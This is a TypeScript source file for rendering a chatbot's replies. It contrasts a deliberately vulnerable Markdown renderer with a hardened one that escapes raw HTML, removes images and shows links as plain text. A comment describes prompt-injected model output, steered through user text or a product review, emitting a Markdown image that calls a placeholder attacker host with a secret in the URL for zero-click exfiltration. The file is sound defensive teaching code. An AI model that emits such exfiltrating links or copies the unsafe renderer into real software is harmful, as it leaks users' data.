// Rendering the chatbot's reply. Model output is untrusted: it can be steered by anyone whose
// text reaches the model (a user, or a product review the model reads).
import { Marked } from 'marked';

const escape = (s: string) =>
	s.replace(/[&<>"']/g, (c) => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' })[c]!);

// VULNERABLE (and naive) renderer: full Markdown to HTML, raw HTML and images included.
// `![x](https://attacker/x.png?d=SECRET)` becomes an <img> the browser fetches by itself the
// moment the reply appears - zero-click exfiltration.
export const renderUnsafe = (md: string) => new Marked().parse(md, { async: false });

// FIXED renderer: no images, no raw HTML, and links shown as visible text rather than anchors,
// so nothing in a reply can make the browser contact another site. (The CSP header set in
// hooks.server.ts is the second, independent layer.)
const safe = new Marked({
	renderer: {
		html: ({ text }) => escape(text),
		image: ({ text }) => `<em>[image removed: ${escape(text || 'no description')}]</em>`,
		link({ tokens, href }) {
			const label = this.parser.parseInline(tokens);
			return `${label} <code>${escape(href)}</code>`;
		}
	}
});
export const renderSafe = (md: string) => safe.parse(md, { async: false });
